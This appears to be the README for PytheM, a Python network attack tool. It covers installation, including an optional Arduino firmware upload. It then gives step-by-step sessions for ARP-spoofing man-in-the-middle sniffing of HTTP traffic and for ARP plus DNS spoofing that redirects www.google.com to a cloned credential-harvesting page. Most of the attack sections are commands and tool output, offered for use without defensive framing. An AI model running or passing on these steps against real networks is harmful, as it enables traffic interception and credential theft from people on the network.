#Installation

$sudo git clone https://github.com/m4n3dw0lf/PytheM/ <br />

(OPTIONAL)<br />
plug your Arduino Leonardo <br />
open the arduino IDE > Tools > Board then select Arduino Leonardo <br />
go to Tools> Serial port and check the serial port of the Arduino Leonardo <br />
press CTRL+O <br />
navigate to the directory: path/../PytheM/core/heart/jarvis/ <br />
select the jarvis.ino file then upload to the Arduino Leonardo. <br />
(CLOSE OPTIONAL) <br />

$cd PytheM<br/>
$sudo pip install -r requirements.txt <br />
$sudo ./pythem <br/>

#ARP spoofing - Man-in-the-middle HTTP

- commands:

pythem> set target<br/>
[+] Enter the target(s): 192.168.1.8<br/>
pythem> set interface<br/>
[+] Enter the interface: wlan0<br/>
pythem> set gateway<br/>
[+] Enter the gateway: 192.168.1.1<br/>
pythem> arpspoof start<br/>
['*'] Setting the packet forwarding.<br/>
['*'] Iptables redefined<br/>
[+] ARP spoofing initialized.<br/>
pythem> sniff<br/>
[+] Enter the filter: port 80<br/>

#ARP+DNS spoof - fake page redirect to credential harvester

(use SET or some site cloner to clone the site of your choice and host in the apache2)<br/> 

- commands:

pythem> set target<br/>
[+] Enter the target(s): 192.168.0.8<br/>
pythem> set interface<br/>
[+] Enter the interface: wlan0<br/>
pythem> set gateway<br/>
[+] Enter the gateway: 192.168.0.1<br/>
pythem> arpspoof start<br/>
['*'] Setting the packet forwarding.<br/>
['*'] Iptables redefined<br/>
[+] ARP spoofing initialized.<br/>
pythem> dnsspoof start<br/>
[+] Domain to be spoofed: www.google.com<br/>
[+] IP address to be redirected: 192.168.0.6<br/>
[+] DNS spoofing initialized<br/>
pythem> sniff<br/>
[+] Enter the filter: dns<br/>
